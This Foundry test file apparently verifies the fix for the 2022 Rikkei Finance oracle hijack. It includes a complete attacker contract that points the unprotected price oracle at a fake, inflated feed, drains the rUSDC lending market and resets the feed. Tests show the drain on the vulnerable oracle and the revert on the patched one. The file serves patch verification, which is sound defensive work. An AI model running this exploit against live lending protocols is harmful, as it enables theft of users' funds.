// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Rikkei Finance (Apr 2022) oracle hijack.
//
// The fix (patch/fix.diff): SimplePriceOracle.setOracleData() starts with
// require(msg.sender == admin, "only admin can set"), the check Rikkei shipped in its
// redeployed oracle. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/...) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-04-Rikkei_exp --match-path test/Rikkei_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IRTokenMin {
    function mint() external payable;
    function borrow(uint256) external returns (uint256);
    function getCash() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
}

interface ICointrollerMin {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
}

interface IOracle {
    function setOracleData(address, address) external;
    function oracleData(address) external view returns (address);
    function getUnderlyingPrice(address) external view returns (uint256);
}

interface IPriceFeedMin {
    function decimals() external view returns (uint8);
    function latestRoundData()
        external
        view
        returns (uint80 roundId, int256 answer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound);
}

IERC20Min constant USDC = IERC20Min(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d);
IRTokenMin constant RBNB = IRTokenMin(0x157822aC5fa0Efe98daa4b0A55450f4a182C10cA);
IRTokenMin constant RUSDC = IRTokenMin(0x916e87d16B2F3E097B9A6375DC7393cf3B5C11f5);
ICointrollerMin constant COINTROLLER = ICointrollerMin(0x4f3e801Bd57dC3D641E72f2774280b21d31F64e4);
IOracle constant ORACLE = IOracle(0xD55f01B4B51B7F48912cD8Ca3CDD8070A1a9DBa5);
IPriceFeedMin constant CHAINLINK_BNB_USD = IPriceFeedMin(0x0567F2323251f0Aab15c8dFb1967E4e8A7D42aeE);
// The admin of Rikkei's redeployed oracle, a constant in the patched contract.
address constant ORACLE_ADMIN = 0x631eC3da0980Eeb4d6656Fe2e478a32b4c8bf9f8;

/// The DeFiHackLabs attack from test/Rikkei_exp.sol (testExploit + the fake feed),
/// moved into its own contract so it can run against both versions.
contract RikkeiAttacker {
    function run(address receiver) external payable {
        RBNB.approve(address(COINTROLLER), type(uint256).max);
        address[] memory rTokens = new address[](1);
        rTokens[0] = address(RBNB);
        COINTROLLER.enterMarkets(rTokens);
        RBNB.mint{value: 100_000_000_000_000}();

        ORACLE.setOracleData(address(RBNB), address(this));

        RUSDC.borrow(RUSDC.getCash());
        USDC.transfer(receiver, USDC.balanceOf(address(this)));

        ORACLE.setOracleData(address(RBNB), address(CHAINLINK_BNB_USD));
    }

    function decimals() external view returns (uint8) {
        return CHAINLINK_BNB_USD.decimals();
    }

    function latestRoundData()
        external
        view
        returns (uint80 roundId, int256 answer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound)
    {
        (roundId, answer, startedAt, updatedAt, answeredInRound) = CHAINLINK_BNB_USD.latestRoundData();
        answer = answer * 1e10;
    }
}

contract RikkeiPatchTest is Test {
    uint256 constant SEED = 100_000_000_000_000; // 0.0001 BNB
    string constant PATCHED_RUNTIME = "patch/runtime/0xd55f01b4b51b7f48912cd8ca3cdd8070a1a9dba5.hex";

    address receiver = makeAddr("receiver");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 16_956_474);
        vm.label(address(ORACLE), "SimplePriceOracle");
        vm.label(address(RUSDC), "rUSDC");
        vm.label(address(RBNB), "rBNB");
    }

    function _applyPatch() internal {
        vm.etch(address(ORACLE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched oracle lets the attack drain the rUSDC market.
    function test_vulnerable_oracleHijackDrainsRUsdc() public {
        uint256 cashBefore = RUSDC.getCash();
        RikkeiAttacker attacker = new RikkeiAttacker();
        attacker.run{value: SEED}(receiver);
        emit log_named_decimal_uint("vulnerable: rUSDC cash before", cashBefore, 18);
        emit log_named_decimal_uint("vulnerable: USDC drained to receiver", USDC.balanceOf(receiver), 18);
        assertEq(USDC.balanceOf(receiver), cashBefore, "whole rUSDC cash drained");
        assertEq(RUSDC.getCash(), 0, "market left with no cash");
    }

    /// The patched oracle: the same attack reverts at setOracleData and nothing leaves the market.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cashBefore = RUSDC.getCash();
        address feedBefore = ORACLE.oracleData(address(RBNB));
        uint256 priceBefore = ORACLE.getUnderlyingPrice(address(RBNB));

        RikkeiAttacker attacker = new RikkeiAttacker();
        vm.expectRevert(bytes("only admin can set"));
        attacker.run{value: SEED}(receiver);

        emit log_named_decimal_uint("patched: rUSDC cash after", RUSDC.getCash(), 18);
        emit log_named_decimal_uint("patched: rBNB price (1e18)", ORACLE.getUnderlyingPrice(address(RBNB)), 18);
        assertEq(RUSDC.getCash(), cashBefore, "rUSDC keeps all its cash");
        assertEq(USDC.balanceOf(receiver), 0, "attacker receives nothing");
        assertEq(RUSDC.borrowBalanceStored(address(attacker)), 0, "no debt booked");
        assertEq(ORACLE.oracleData(address(RBNB)), feedBefore, "rBNB feed unchanged");
        assertEq(feedBefore, address(CHAINLINK_BNB_USD), "rBNB still priced by Chainlink");
        assertEq(ORACLE.getUnderlyingPrice(address(RBNB)), priceBefore, "rBNB price unchanged");
    }

    /// The patch keeps the oracle administrable and prices honest: the admin can still
    /// repoint a feed, the real price keeps flowing, and an honest borrower can borrow
    /// against real collateral value.
    function test_patched_adminSetsFeedAndHonestBorrowWorks() public {
        _applyPatch();
        uint256 bnbPrice = ORACLE.getUnderlyingPrice(address(RBNB));
        (, int256 answer,,,) = CHAINLINK_BNB_USD.latestRoundData();
        assertEq(bnbPrice, uint256(answer) * 1e10, "real BNB/USD price, 1e18-scaled");

        // A random caller still cannot touch a feed.
        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("only admin can set"));
        ORACLE.setOracleData(address(RBNB), address(0xdead));

        // The admin can repoint and restore a feed.
        vm.prank(ORACLE_ADMIN);
        ORACLE.setOracleData(address(RBNB), address(0xdead));
        assertEq(ORACLE.oracleData(address(RBNB)), address(0xdead));
        vm.prank(ORACLE_ADMIN);
        ORACLE.setOracleData(address(RBNB), address(CHAINLINK_BNB_USD));
        assertEq(ORACLE.getUnderlyingPrice(address(RBNB)), bnbPrice, "price restored");

        // An honest user supplies 1 BNB and borrows 100 USDC against it.
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        vm.startPrank(alice);
        address[] memory rTokens = new address[](1);
        rTokens[0] = address(RBNB);
        COINTROLLER.enterMarkets(rTokens);
        RBNB.mint{value: 1 ether}();
        assertEq(RUSDC.borrow(100 ether), 0, "borrow succeeds (error code 0)");
        vm.stopPrank();
        assertEq(USDC.balanceOf(alice), 100 ether, "alice received 100 USDC");
        emit log_named_decimal_uint("patched: rBNB price (1e18)", bnbPrice, 18);
        emit log_named_decimal_uint("patched: alice borrowed USDC", USDC.balanceOf(alice), 18);
    }
}
